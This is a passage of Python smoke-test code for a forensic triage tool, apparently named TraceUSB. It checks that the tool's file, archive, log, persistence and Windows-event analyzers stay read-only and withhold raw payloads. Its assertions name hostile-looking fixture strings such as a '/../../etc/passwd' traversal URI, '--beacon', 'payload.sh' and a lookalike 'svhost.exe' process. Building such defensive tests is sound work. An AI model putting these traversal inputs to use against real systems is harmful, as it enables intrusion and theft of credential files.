            if isinstance(packaged_import_libraries, list)
            and packaged_import_libraries
            and isinstance(packaged_import_libraries[0], dict)
            else {}
        )
        packaged_exports = packaged_pe.get("exports", {})
        packaged_export_entries = packaged_exports.get("entries", [])
        packaged_forwarded_export = next(
            (
                item
                for item in packaged_export_entries
                if isinstance(item, dict)
                and item.get("name") == "ForwardedBeta"
            ),
            {},
        )
        runtime_file_sample_analyze_linkage_valid = (
            packaged_imports.get("parsed") is True
            and packaged_imports.get("returned_library_count") == 1
            and packaged_import_library.get("name") == "KERNEL32.dll"
            and packaged_import_library.get("symbols")
            == [
                {
                    "index": 0,
                    "kind": "name",
                    "name": "CreateFileW",
                    "hint": 0x33,
                    "ordinal": None,
                },
                {
                    "index": 1,
                    "kind": "ordinal",
                    "name": None,
                    "hint": None,
                    "ordinal": 7,
                },
            ]
            and packaged_exports.get("parsed") is True
            and packaged_exports.get("module_name") == "traceusb-fixture.dll"
            and packaged_exports.get("returned_export_count") == 3
            and packaged_forwarded_export.get("ordinal") == 2
            and packaged_forwarded_export.get("forwarder")
            == "NTDLL.RtlZeroMemory"
            and packaged_file_sample_outcome.details.get("coverage", {}).get(
                "pe_imports_complete"
            )
            is True
            and packaged_file_sample_outcome.details.get("coverage", {}).get(
                "pe_exports_complete"
            )
            is True
        )
        runtime_file_sample_analyze_ioc_candidate = (
            packaged_file_sample_outcome.details.get("ioc_candidates", {}).get(
                "ipv4"
            )
            == ["203.0.113.23"]
            and packaged_file_sample_outcome.details.get(
                "ioc_candidates",
                {},
            ).get("url")
            == ["https://update.example.test/a"]
        )
        runtime_file_sample_analyze_no_raw_payload = (
            packaged_file_sample_outcome.details.get("raw_payload_not_returned")
            is True
            and "TRACEUSB_PORTABLE_SAMPLE_RAW_MARKER"
            not in packaged_file_sample_details_json
            and packaged_file_sample_outcome.details.get(
                "host_path_not_returned"
            )
            is True
            and str(file_sample_source) not in packaged_file_sample_details_json
            and '"payload":' not in packaged_file_sample_details_json
        )
        runtime_file_sample_analyze_no_verdict = (
            packaged_file_sample_outcome.details.get("sample_executed") is False
            and packaged_file_sample_outcome.details.get(
                "external_lookup_performed"
            )
            is False
            and packaged_file_sample_outcome.details.get("malware_confirmed")
            is False
            and packaged_file_sample_outcome.details.get(
                "incident_attribution"
            )
            is False
        )
        runtime_file_sample_analyze_read_only = not any(
            packaged_file_sample_outcome.side_effects.model_dump().values()
        )
        safe_archive_source = (
            home
            / "cases"
            / args.case_id
            / "imports"
            / "portable-safe-archive-smoke.zip"
        )
        safe_archive_payload = build_synthetic_safe_archive()
        safe_archive_source.write_bytes(safe_archive_payload)
        packaged_safe_archive_evidence = packaged_import_evidence_path(
            packaged_runtime,
            args.case_id,
            safe_archive_source,
            "archive_file",
        )
        runtime_safe_archive_import_binary_safe = (
            packaged_safe_archive_evidence.detected_format == "zip"
            and packaged_safe_archive_evidence.raw_preview.get("binary") is True
            and packaged_safe_archive_evidence.raw_preview.get(
                "members_inventory_performed"
            )
            is False
            and all(
                not values
                for values in packaged_safe_archive_evidence.ioc_summary.values()
            )
        )
        safe_archive_evidence_before = packaged_list_evidence(
            packaged_runtime,
            args.case_id,
        )
        safe_archive_audits_before = packaged_list_audit_events(
            packaged_runtime,
            args.case_id,
        )
        safe_archive_tasks_before = packaged_list_tasks(
            packaged_runtime,
            args.case_id,
        )
        safe_archive_commands_before = packaged_list_commands(
            packaged_runtime,
            args.case_id,
        )
        safe_archive_graph_before = packaged_read_graph(
            packaged_runtime,
            args.case_id,
        )
        safe_archive_files_before = {
            path.relative_to(packaged_runtime.case_dir(args.case_id)).as_posix()
            for path in packaged_runtime.case_dir(args.case_id).rglob("*")
            if path.is_file()
        }
        packaged_safe_archive_arguments = packaged_registry.validate(
            "safe_archive_inventory",
            "1.0.0",
            {"evidence_id": packaged_safe_archive_evidence.evidence_id},
        )
        packaged_safe_archive_outcome = packaged_registry.execute(
            "safe_archive_inventory",
            "1.0.0",
            args.case_id,
            packaged_safe_archive_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-SAFE-ARCHIVE-INVENTORY",
        )
        packaged_safe_archive_details = packaged_safe_archive_outcome.details
        packaged_safe_archive_details_json = json.dumps(
            packaged_safe_archive_details,
            ensure_ascii=False,
            sort_keys=True,
        )
        packaged_safe_archive_summary = packaged_safe_archive_details.get(
            "archive",
            {},
        )
        packaged_safe_archive_collisions = packaged_safe_archive_summary.get(
            "collision_group_counts",
            {},
        )
        runtime_safe_archive_inventory_status = (
            packaged_safe_archive_outcome.status.value
        )
        runtime_safe_archive_inventory_expected_metadata = (
            packaged_safe_archive_details.get("schema_version")
            == "traceusb.safe_archive_inventory.v2"
            and packaged_safe_archive_summary.get("member_count") == 13
            and packaged_safe_archive_summary.get("encrypted_member_count") == 1
            and packaged_safe_archive_summary.get(
                "nested_archive_candidate_count"
            )
            == 1
            and packaged_safe_archive_summary.get("unsafe_path_member_count") == 1
            and packaged_safe_archive_summary.get(
                "unsupported_compression_member_count"
            )
            == 1
            and packaged_safe_archive_summary.get("link_member_count") == 1
            and packaged_safe_archive_collisions.get("exact_duplicate", 0) >= 1
            and packaged_safe_archive_collisions.get("casefold", 0) >= 1
            and packaged_safe_archive_collisions.get("unicode_nfc", 0) >= 1
            and packaged_safe_archive_details.get("coverage", {}).get(
                "central_directory_complete"
            )
            is True
        )
        runtime_safe_archive_inventory_local_headers_valid = (
            packaged_safe_archive_details.get("coverage", {}).get(
                "local_headers_complete"
            )
            is True
            and packaged_safe_archive_details.get("coverage", {}).get(
                "local_headers_consistent"
            )
            is True
            and packaged_safe_archive_summary.get(
                "local_header_inconsistent_member_count"
            )
            == 0
            and packaged_safe_archive_summary.get("member_extent_overlap_count")
            == 0
        )
        runtime_safe_archive_inventory_blocked = (
            packaged_safe_archive_details.get("extraction_policy", {}).get(
                "blocked"
            )
            is True
            and set(
                packaged_safe_archive_details.get("extraction_policy", {}).get(
                    "reason_codes",
                    [],
                )
            )
            >= {
                "encrypted_member",
                "link_member",
                "member_path_collision",
                "unsafe_member_path",
                "unsupported_compression",
            }
        )
        runtime_safe_archive_inventory_no_raw_member = (
            packaged_safe_archive_details.get("raw_member_bytes_not_returned")
            is True
            and "TRACEUSB_PORTABLE_ARCHIVE_RAW_MEMBER_MARKER"
            not in packaged_safe_archive_details_json
            and str(safe_archive_source) not in packaged_safe_archive_details_json
            and '"raw_member_bytes":' not in packaged_safe_archive_details_json
            and '"member_comment":' not in packaged_safe_archive_details_json
            and '"extra_field":' not in packaged_safe_archive_details_json
        )
        runtime_safe_archive_inventory_no_verdict = (
            packaged_safe_archive_details.get("member_content_read") is False
            and packaged_safe_archive_details.get("members_extracted") is False
            and packaged_safe_archive_details.get("external_lookup_performed")
            is False
            and packaged_safe_archive_details.get("confirmed_fact") is False
            and packaged_safe_archive_details.get("malware_confirmed") is False
            and packaged_safe_archive_details.get("incident_attribution") is False
        )
        safe_archive_files_after = {
            path.relative_to(packaged_runtime.case_dir(args.case_id)).as_posix()
            for path in packaged_runtime.case_dir(args.case_id).rglob("*")
            if path.is_file()
        }
        runtime_safe_archive_inventory_read_only = (
            not any(
                packaged_safe_archive_outcome.side_effects.model_dump().values()
            )
            and packaged_list_evidence(packaged_runtime, args.case_id)
            == safe_archive_evidence_before
            and packaged_list_audit_events(packaged_runtime, args.case_id)
            == safe_archive_audits_before
            and packaged_list_tasks(packaged_runtime, args.case_id)
            == safe_archive_tasks_before
            and packaged_list_commands(packaged_runtime, args.case_id)
            == safe_archive_commands_before
            and packaged_read_graph(packaged_runtime, args.case_id)
            == safe_archive_graph_before
            and safe_archive_files_after == safe_archive_files_before
        )
        packaged_web_log_import = json.loads(
            web_log_import_body.decode("utf-8")
        )
        packaged_auth_log_import = json.loads(
            auth_log_import_body.decode("utf-8")
        )
        packaged_web_log_arguments = packaged_registry.validate(
            "web_log_analyze",
            "1.0.0",
            {
                "evidence_ids": [
                    packaged_web_log_import["evidence_id"],
                    packaged_auth_log_import["evidence_id"],
                ],
                "assume_year": 2026,
            },
        )
        packaged_web_log_outcome = packaged_registry.execute(
            "web_log_analyze",
            "1.0.0",
            args.case_id,
            packaged_web_log_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-WEB-LOG-ANALYZE",
        )
        packaged_web_log_details_json = json.dumps(
            packaged_web_log_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_web_log_analyze_status = packaged_web_log_outcome.status.value
        runtime_web_log_analyze_suspicious_uri = any(
            item.get("kind") == "suspicious_uri"
            for item in packaged_web_log_outcome.details.get("findings", [])
            if isinstance(item, dict)
        )
        runtime_web_log_analyze_auth_burst = any(
            item.get("kind") == "auth_failure_burst"
            for item in packaged_web_log_outcome.details.get("findings", [])
            if isinstance(item, dict)
        )
        runtime_web_log_analyze_correlation = any(
            item.get("hypothesis_type") == "web_auth_candidate_path"
            for item in packaged_web_log_outcome.details.get("correlations", [])
            if isinstance(item, dict)
        )
        runtime_web_log_analyze_has_evidence_anchors = any(
            bool(item.get("event_anchors"))
            for item in packaged_web_log_outcome.details.get("findings", [])
            if isinstance(item, dict)
        )
        runtime_web_log_analyze_no_raw_events = (
            packaged_web_log_outcome.details.get("raw_events_not_returned") is True
            and "raw_line" not in packaged_web_log_details_json
            and "web_events" not in packaged_web_log_details_json
            and "auth_events" not in packaged_web_log_details_json
            and "/../../etc/passwd" not in packaged_web_log_details_json
            and "password for root" not in packaged_web_log_details_json
        )
        runtime_web_log_analyze_read_only = not any(
            packaged_web_log_outcome.side_effects.model_dump().values()
        )
        packaged_linux_imports = [
            json.loads(body.decode("utf-8"))
            for body in (
                linux_process_import_body,
                linux_network_import_body,
                linux_cron_import_body,
                linux_systemd_import_body,
                auth_log_import_body,
            )
        ]
        packaged_linux_arguments = packaged_registry.validate(
            "linux_triage_analyze",
            "1.0.0",
            {
                "evidence_ids": [
                    item["evidence_id"] for item in packaged_linux_imports
                ],
                "assume_year": 2026,
            },
        )
        packaged_linux_outcome = packaged_registry.execute(
            "linux_triage_analyze",
            "1.0.0",
            args.case_id,
            packaged_linux_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-LINUX-TRIAGE-ANALYZE",
        )
        packaged_linux_details_json = json.dumps(
            packaged_linux_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_linux_triage_analyze_status = packaged_linux_outcome.status.value
        packaged_linux_findings = packaged_linux_outcome.details.get("findings", [])
        packaged_linux_finding_kinds = {
            item.get("kind")
            for item in packaged_linux_findings
            if isinstance(item, dict)
        }
        runtime_linux_triage_analyze_process = (
            "linux_suspicious_process_path" in packaged_linux_finding_kinds
        )
        runtime_linux_triage_analyze_network = bool(
            {
                "linux_suspicious_outbound_connection",
                "linux_suspicious_listener",
            }
            & packaged_linux_finding_kinds
        )
        runtime_linux_triage_analyze_persistence = bool(
            {
                "linux_cron_persistence",
                "linux_systemd_persistence",
            }
            & packaged_linux_finding_kinds
        )
        runtime_linux_triage_analyze_auth_burst = (
            "linux_auth_failure_burst" in packaged_linux_finding_kinds
        )
        runtime_linux_triage_analyze_hypothesis = bool(
            packaged_linux_outcome.details.get("hypotheses")
        )
        runtime_linux_triage_analyze_has_evidence_anchors = any(
            bool(item.get("event_anchors"))
            for item in packaged_linux_findings
            if isinstance(item, dict)
        )
        runtime_linux_triage_analyze_no_raw_observations = (
            packaged_linux_outcome.details.get("raw_observations_not_returned")
            is True
            and '"processes":' not in packaged_linux_details_json
            and '"network_connections":' not in packaged_linux_details_json
            and '"cron_entries":' not in packaged_linux_details_json
            and '"systemd_units":' not in packaged_linux_details_json
            and '"auth_events":' not in packaged_linux_details_json
            and "raw_line" not in packaged_linux_details_json
            and "--beacon" not in packaged_linux_details_json
            and "payload.sh" not in packaged_linux_details_json
            and "ExecStart=" not in packaged_linux_details_json
            and "password for root" not in packaged_linux_details_json
        )
        runtime_linux_triage_analyze_read_only = not any(
            packaged_linux_outcome.side_effects.model_dump().values()
        )
        packaged_persistence_evidence_ids = [
            item["evidence_id"]
            for item in packaged_evidence_read.get("evidence", [])
            if item.get("source_type")
            in {
                "windows_services",
                "windows_startup_commands",
                "windows_run_keys",
                "windows_scheduled_tasks",
            }
        ]
        packaged_persistence_arguments = packaged_registry.validate(
            "persistence_analyze",
            "1.0.0",
            {
                "evidence_ids": packaged_persistence_evidence_ids,
                "indicator_hints": [
                    {
                        "indicator_id": "ioc-1",
                        "kind": "ipv4",
                        "value": "203.0.113.23",
                    },
                    {
                        "indicator_id": "proc-1",
                        "kind": "process_name",
                        "value": "svhost.exe",
                    },
                ],
            },
        )
        packaged_persistence_outcome = packaged_registry.execute(
            "persistence_analyze",
            "1.0.0",
            args.case_id,
            packaged_persistence_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-PERSISTENCE-ANALYZE",
        )
        packaged_persistence_details_json = json.dumps(
            packaged_persistence_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_persistence_analyze_status = (
            packaged_persistence_outcome.status.value
        )
        packaged_persistence_matches = packaged_persistence_outcome.details.get(
            "matches",
            [],
        )
        runtime_persistence_analyze_ioc_match = any(
            item.get("indicator_id") == "ioc-1"
            and item.get("indicator_value") == "203.0.113.23"
            for item in packaged_persistence_matches
            if isinstance(item, dict)
        )
        runtime_persistence_analyze_process_match = any(
            item.get("indicator_id") == "proc-1"
            and item.get("record_anchor", {}).get("executable_name")
            == "svhost.exe"
            for item in packaged_persistence_matches
            if isinstance(item, dict)
        )
        runtime_persistence_analyze_hypothesis = bool(
            packaged_persistence_outcome.details.get("hypotheses")
        )
        packaged_persistence_anchored_items = [
            *packaged_persistence_matches,
            *packaged_persistence_outcome.details.get("hypotheses", []),
        ]
        runtime_persistence_analyze_has_evidence_anchors = bool(
            packaged_persistence_anchored_items
        ) and all(
            isinstance(item.get("record_anchor"), dict)
            and str(item["record_anchor"].get("evidence_id") or "").startswith("EV-")
            and int(item["record_anchor"].get("record_index") or 0) >= 1
            for item in packaged_persistence_anchored_items
            if isinstance(item, dict)
        )
        runtime_persistence_analyze_no_raw_records = (
            packaged_persistence_outcome.details.get("raw_records_not_returned")
            is True
            and '"raw":' not in packaged_persistence_details_json
            and '"command":' not in packaged_persistence_details_json
            and '"user":' not in packaged_persistence_details_json
            and '"path":' not in packaged_persistence_details_json
            and "finance01" not in packaged_persistence_details_json
            and "C:\\\\Users" not in packaged_persistence_details_json
            and "HKCU\\\\Software" not in packaged_persistence_details_json
            and "\\\\Finance\\\\CacheUpdate"
            not in packaged_persistence_details_json
        )
        runtime_persistence_analyze_graph_not_authority = (
            packaged_persistence_outcome.details.get("graph_not_used_as_authority")
            is True
            and "graph_node" not in packaged_persistence_details_json
            and "graph_edge" not in packaged_persistence_details_json
            and "EDGE-PERSIST" not in packaged_persistence_details_json
        )
        runtime_persistence_analyze_command_outputs_not_consumed = (
            packaged_persistence_outcome.details.get(
                "command_outputs_not_consumed"
            )
            is True
        )
        runtime_persistence_analyze_read_only = not any(
            packaged_persistence_outcome.side_effects.model_dump().values()
        )
        packaged_windows_transition_source = (
            home / "runtime" / "portable-windows-auth-transition.json"
        )
        packaged_windows_transition_source.parent.mkdir(parents=True, exist_ok=True)
        packaged_windows_transition_rows = [
            {
                "TimeCreated": event_time,
                "Id": 4625,
                "ProviderName": "Microsoft-Windows-Security-Auditing",
                "LevelDisplayName": "Information",
                "LogName": "Security",
                "MachineName": "TRACEUSB-PORTABLE-TRANSITION",
                "RecordId": index,
                "EventData": {
                    "TargetUserName": "portable-transition-user",
                    "LogonType": "3",
                    "IpAddress": "203.0.113.88",
                    "Status": "0xC000006D",
                    "SubStatus": "0xC000006A",
                },
            }
            for index, event_time in enumerate(
                (
                    "2026-08-15T00:00:00Z",
                    "2026-08-15T00:01:00Z",
                    "2026-08-15T00:02:00Z",
                ),
                start=1,
            )
        ]
        packaged_windows_transition_rows.extend(
            [
                {
                    "TimeCreated": "2026-08-15T00:05:00Z",
                    "Id": 4624,
                    "ProviderName": "Microsoft-Windows-Security-Auditing",
                    "LevelDisplayName": "Information",
                    "LogName": "Security",
                    "MachineName": "TRACEUSB-PORTABLE-TRANSITION",
                    "RecordId": 4,
                    "EventData": {
                        "TargetUserName": "portable-transition-user",
                        "LogonType": "3",
                        "IpAddress": "203.0.113.88",
                    },
                },
                {
                    "TimeCreated": "2026-08-15T00:05:01Z",
                    "Id": 4688,
                    "ProviderName": "Microsoft-Windows-Security-Auditing",
                    "LevelDisplayName": "Information",
                    "LogName": "Security",
                    "MachineName": "TRACEUSB-PORTABLE-TRANSITION",
                    "RecordId": 5,
                },
            ]
        )
        packaged_windows_transition_source.write_text(
            json.dumps(packaged_windows_transition_rows),
            encoding="utf-8",
        )
        try:
            packaged_windows_transition_evidence = packaged_import_evidence_path(
                packaged_runtime,
                args.case_id,
                packaged_windows_transition_source,
                "windows_event_log",
            )
        finally:
            packaged_windows_transition_source.unlink(missing_ok=True)
        packaged_windows_event_evidence_id = (
            packaged_windows_transition_evidence.evidence_id
        )
        packaged_windows_event_arguments = packaged_registry.validate(
            "windows_event_analyze",
            "1.0.0",
            {
                "evidence_ids": [packaged_windows_event_evidence_id],
                "event_id_hints": [4625, 4688],
            },
        )
        packaged_windows_event_outcome = packaged_registry.execute(
            "windows_event_analyze",
            "1.0.0",
            args.case_id,
            packaged_windows_event_arguments,
            runtime_tool_call_id="AGTC-PORTABLE-WINDOWS-EVENT-ANALYZE",
        )
        packaged_windows_event_details_json = json.dumps(
            packaged_windows_event_outcome.details,
            ensure_ascii=False,
            sort_keys=True,
        )
        runtime_windows_event_analyze_status = (
            packaged_windows_event_outcome.status.value
        )
        packaged_windows_event_query_matches = (
            packaged_windows_event_outcome.details.get("query_matches", [])
        )
        packaged_windows_event_observations = (
            packaged_windows_event_outcome.details.get(
                "security_observations",
                [],
            )
        )
        packaged_windows_event_authentication_observations = (
            packaged_windows_event_outcome.details.get(
                "authentication_observations",
                [],
            )
        )
        runtime_windows_event_analyze_query_match = {
            item.get("event_id")
            for item in packaged_windows_event_query_matches
            if isinstance(item, dict)
        } == {4625, 4688}
        runtime_windows_event_analyze_auth_failure = any(
            item.get("category") == "authentication_failure"
            for item in packaged_windows_event_observations
            if isinstance(item, dict)
        )
        runtime_windows_event_analyze_process_creation = any(
            item.get("category") == "process_creation"
            for item in packaged_windows_event_observations
            if isinstance(item, dict)
        )
        packaged_windows_event_auth_failure = next(
            (
                item
                for item in packaged_windows_event_authentication_observations
                if isinstance(item, dict)
                and item.get("category") == "authentication_failure"
            ),
            {},
        )
        packaged_windows_event_auth_success = next(
            (
                item
                for item in packaged_windows_event_authentication_observations
                if isinstance(item, dict)
                and item.get("category") == "authentication_success"
            ),
            {},
        )
        packaged_windows_event_auth_coverage = next(
            (
                item
                for item in packaged_windows_event_outcome.details.get(
                    "coverage",
                    [],
                )
                if isinstance(item, dict)
            ),
            {},
        )
        runtime_windows_event_analyze_structured_authentication = (
            packaged_windows_event_outcome.details.get("schema_version")
            == "traceusb.windows_event_analysis.v5"
            and packaged_windows_event_outcome.details.get(
                "authentication_observation_count"
            )
            == 4
            and packaged_windows_event_outcome.details.get(
                "returned_authentication_observation_count"
            )
            == 4
            and packaged_windows_event_auth_coverage.get(
                "authentication_event_count"
            )
            == 4
            and packaged_windows_event_auth_coverage.get(
                "structured_authentication_event_count"
            )
            == 4
            and packaged_windows_event_auth_failure.get("details", {}).get(
                "target_user"
            )
            == "portable-transition-user"
            and packaged_windows_event_auth_failure.get("details", {}).get(
                "source_ip"
            )
            == "203.0.113.88"
            and packaged_windows_event_auth_failure.get("details", {}).get(
                "status"
            )
            == "0xC000006D"
            and packaged_windows_event_auth_failure.get("details", {}).get(
                "sub_status"
            )
            == "0xC000006A"
            and packaged_windows_event_auth_success.get("details", {}).get(
                "source_ip"
            )
            == "203.0.113.88"
            and packaged_windows_event_auth_success.get("details", {}).get(
                "logon_type_label"
            )
            == "network"
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_burst_analysis",
                {},
            ).get("schema_version")
            == "traceusb.windows_authentication_failure_bursts.v1"
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_burst_analysis",
                {},
            ).get("candidate_count")
            == 3
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_bursts_bounded"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_bursts_server_recomputed"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_bursts_not_attack_verdict"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_duplicate_exports_not_deduplicated"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_group_dimensions_overlap"
            )
            is True
        )
        packaged_windows_event_transition = packaged_windows_event_outcome.details.get(
            "authentication_failure_then_success_analysis",
            {},
        )
        runtime_windows_event_failure_then_success_v5 = (
            packaged_windows_event_transition.get("schema_version")
            == "traceusb.windows_authentication_failure_then_success_candidates.v1"
            and packaged_windows_event_transition.get("candidate_count") == 1
            and packaged_windows_event_transition.get("returned_candidate_count")
            == 1
            and packaged_windows_event_transition.get("scan_complete") is True
            and len(packaged_windows_event_transition.get("candidates", [])) == 1
            and packaged_windows_event_transition["candidates"][0].get(
                "failure_count"
            )
            == 3
            and packaged_windows_event_transition["candidates"][0].get(
                "lookback_duration_seconds"
            )
            == 300
            and packaged_windows_event_transition["candidates"][0].get(
                "target_computer"
            )
            == "TRACEUSB-PORTABLE-TRANSITION"
            and packaged_windows_event_transition["candidates"][0].get(
                "source_ip"
            )
            == "203.0.113.88"
            and packaged_windows_event_transition["candidates"][0].get(
                "target_user"
            )
            == "portable-transition-user"
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_then_success_server_recomputed"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "authentication_failure_then_success_not_credential_verdict"
            )
            is True
        )
        runtime_windows_event_authentication_status_semantics = (
            packaged_windows_event_auth_failure.get("details", {}).get(
                "status_semantic"
            )
            == "bad_username_or_authentication_information"
            and packaged_windows_event_auth_failure.get("details", {}).get(
                "sub_status_semantic"
            )
            == "bad_password"
            and "status_semantic"
            not in packaged_windows_event_auth_failure.get("present_fields", [])
            and "sub_status_semantic"
            not in packaged_windows_event_auth_failure.get("present_fields", [])
            and packaged_windows_event_outcome.details.get(
                "authentication_status_semantics_closed"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "authentication_status_semantics_server_recomputed"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "authentication_status_semantics_not_credential_verdict"
            )
            is True
        )
        packaged_windows_event_anchored_items = [
            *packaged_windows_event_query_matches,
            *packaged_windows_event_observations,
            *packaged_windows_event_authentication_observations,
        ]
        runtime_windows_event_analyze_has_evidence_anchors = bool(
            packaged_windows_event_anchored_items
        ) and all(
            isinstance(item.get("record_anchor"), dict)
            and item["record_anchor"].get("evidence_id")
            == packaged_windows_event_evidence_id
            and int(item["record_anchor"].get("record_index") or 0) >= 1
            for item in packaged_windows_event_anchored_items
            if isinstance(item, dict)
        )
        runtime_windows_event_analyze_no_raw_events = (
            packaged_windows_event_outcome.details.get("raw_events_not_returned")
            is True
            and '"message":' not in packaged_windows_event_details_json
            and '"record_id":' not in packaged_windows_event_details_json
            and "message-only-user" not in packaged_windows_event_details_json
            and "message-only-success" not in packaged_windows_event_details_json
            and "198.51.100.250" not in packaged_windows_event_details_json
            and "WindowsPowerShell" not in packaged_windows_event_details_json
            and "powershell.exe" not in packaged_windows_event_details_json
            and "991201" not in packaged_windows_event_details_json
        )
        runtime_windows_event_analyze_message_not_parsed = (
            packaged_windows_event_outcome.details.get("message_not_parsed")
            is True
            and packaged_windows_event_outcome.details.get("xml_not_parsed")
            is True
            and packaged_windows_event_outcome.details.get(
                "structured_fields_are_export_observations"
            )
            is True
        )
        runtime_windows_event_analyze_no_authentication_material = (
            packaged_windows_event_outcome.details.get(
                "passwords_and_authentication_material_not_returned"
            )
            is True
            and '"password":' not in packaged_windows_event_details_json
            and '"hash":' not in packaged_windows_event_details_json
            and '"token":' not in packaged_windows_event_details_json
            and '"sid":' not in packaged_windows_event_details_json
            and '"xml":' not in packaged_windows_event_details_json
        )
        runtime_windows_event_analyze_native_evtx_not_consumed = (
            packaged_windows_event_outcome.details.get(
                "native_evtx_not_consumed"
            )
            is True
            and packaged_windows_event_outcome.details.get(
                "commands_not_executed"
            )
            is True
        )
        runtime_windows_event_analyze_derived_not_authority = (
            packaged_windows_event_outcome.details.get(
                "derived_artifacts_not_used_as_authority"
            )
            is True
        )
        runtime_windows_event_analyze_read_only = not any(
            packaged_windows_event_outcome.side_effects.model_dump().values()
        )
        log_import = json.loads(log_import_body.decode("utf-8"))
        upload_import = json.loads(upload_import_body.decode("utf-8"))
        staged_attachment = json.loads(staged_attachment_body.decode("utf-8"))
        staged_attachment_list = json.loads(
            staged_attachment_list_body.decode("utf-8")
        )
        bundle_import = json.loads(bundle_import_body.decode("utf-8"))
        bundle_pre_graph = json.loads(bundle_pre_graph_body.decode("utf-8"))
        bundle_pre_tasks = json.loads(bundle_pre_tasks_body.decode("utf-8"))
        bundle_post_graph = json.loads(bundle_post_graph_body.decode("utf-8"))
        bundle_post_tasks = json.loads(bundle_post_tasks_body.decode("utf-8"))
        mapping_preview = json.loads(mapping_preview_body.decode("utf-8"))
        mapping_apply = json.loads(mapping_apply_body.decode("utf-8"))
        mapping_wizard_transform_preview = json.loads(
            mapping_wizard_transform_preview_body.decode("utf-8")
        )
        mapping_wizard_apply = json.loads(mapping_wizard_apply_body.decode("utf-8"))
        mapping_wizard_pre_graph = json.loads(
            mapping_wizard_pre_graph_body.decode("utf-8")
        )
        mapping_wizard_pre_tasks = json.loads(
            mapping_wizard_pre_tasks_body.decode("utf-8")
        )
        mapping_wizard_pre_commands = json.loads(
            mapping_wizard_pre_commands_body.decode("utf-8")
        )
        mapping_wizard_post_graph = json.loads(
            mapping_wizard_post_graph_body.decode("utf-8")
        )
        mapping_wizard_post_tasks = json.loads(
            mapping_wizard_post_tasks_body.decode("utf-8")
        )
        mapping_wizard_post_commands = json.loads(
            mapping_wizard_post_commands_body.decode("utf-8")
        )
        mapping_template_save_text = json.dumps(mapping_template_save, ensure_ascii=False)
        mapping_template_get_text = json.dumps(mapping_template_get, ensure_ascii=False)
        nat_trace_after_import = json.loads(nat_trace_after_import_body.decode("utf-8"))
        nat_trace_mapped = json.loads(nat_trace_mapped_body.decode("utf-8"))
        event_parse = json.loads(event_parse_body.decode("utf-8"))
        evtx_import = json.loads(evtx_import_body.decode("utf-8"))
        evtx_parse = json.loads(evtx_parse_body.decode("utf-8"))
        recommendations = json.loads(recommendations_body.decode("utf-8"))
        task_transition = json.loads(task_transition_body.decode("utf-8"))
        progress_artifact = json.loads(progress_artifact_body.decode("utf-8"))
        loop_result = json.loads(loop_body.decode("utf-8"))
        ai_context_pre_graph = json.loads(ai_context_pre_graph_body.decode("utf-8"))
        ai_context_pre_tasks = json.loads(ai_context_pre_tasks_body.decode("utf-8"))
        ai_context_list = json.loads(ai_context_list_body.decode("utf-8"))
        ai_context_detail = json.loads(ai_context_read_body.decode("utf-8"))
        ai_context_post_graph = json.loads(ai_context_post_graph_body.decode("utf-8"))
        ai_context_post_tasks = json.loads(ai_context_post_tasks_body.decode("utf-8"))
        notebook = json.loads(notebook_body.decode("utf-8"))
        mission = json.loads(mission_body.decode("utf-8"))
        findings = json.loads(findings_body.decode("utf-8"))
        response_guidance = json.loads(
            response_guidance_body.decode("utf-8")
        )
        notebook_pre_graph = json.loads(notebook_pre_graph_body.decode("utf-8"))
        notebook_pre_tasks = json.loads(notebook_pre_tasks_body.decode("utf-8"))
        notebook_pre_audit = json.loads(notebook_pre_audit_body.decode("utf-8"))
        notebook_post_graph = json.loads(notebook_post_graph_body.decode("utf-8"))
        notebook_post_tasks = json.loads(notebook_post_tasks_body.decode("utf-8"))
        notebook_post_audit = json.loads(notebook_post_audit_body.decode("utf-8"))
        agent_chat = json.loads(agent_chat_body.decode("utf-8"))
        agent_chat_pre_commands = json.loads(
            agent_chat_pre_commands_body.decode("utf-8")
        )
        request_pack_payload = json.loads(request_pack_body.decode("utf-8"))
        request_pack_pre_graph = json.loads(
            request_pack_pre_graph_body.decode("utf-8")
        )
        request_pack_pre_tasks = json.loads(
            request_pack_pre_tasks_body.decode("utf-8")
        )
        request_pack_pre_commands = json.loads(
            request_pack_pre_commands_body.decode("utf-8")
        )
        request_pack_post_graph = json.loads(
            request_pack_post_graph_body.decode("utf-8")
        )
        request_pack_post_tasks = json.loads(
            request_pack_post_tasks_body.decode("utf-8")
        )
        request_pack_post_commands = json.loads(
            request_pack_post_commands_body.decode("utf-8")
        )
        reply_import = json.loads(reply_import_body.decode("utf-8"))
        blocker_link = json.loads(blocker_link_body.decode("utf-8"))
        blocker_pre_tasks = json.loads(blocker_pre_tasks_body.decode("utf-8"))
        blocker_pre_graph = json.loads(blocker_pre_graph_body.decode("utf-8"))
        blocker_pre_commands = json.loads(blocker_pre_commands_body.decode("utf-8"))
        blocker_post_link_tasks = json.loads(
            blocker_post_link_tasks_body.decode("utf-8")
        )
        blocker_post_link_graph = json.loads(
            blocker_post_link_graph_body.decode("utf-8")
        )
        blocker_post_link_commands = json.loads(
            blocker_post_link_commands_body.decode("utf-8")
        )
        blocker_resume = json.loads(blocker_resume_body.decode("utf-8"))
        blocker_status_after_resume = json.loads(
            blocker_status_after_resume_body.decode("utf-8")
        )
        web_log_import = json.loads(web_log_import_body.decode("utf-8"))
        auth_log_import = json.loads(auth_log_import_body.decode("utf-8"))
        web_log_analysis_preview = json.loads(
            web_log_analysis_preview_body.decode("utf-8")
        )
        web_log_analysis_commit = json.loads(
            web_log_analysis_commit_body.decode("utf-8")
        )
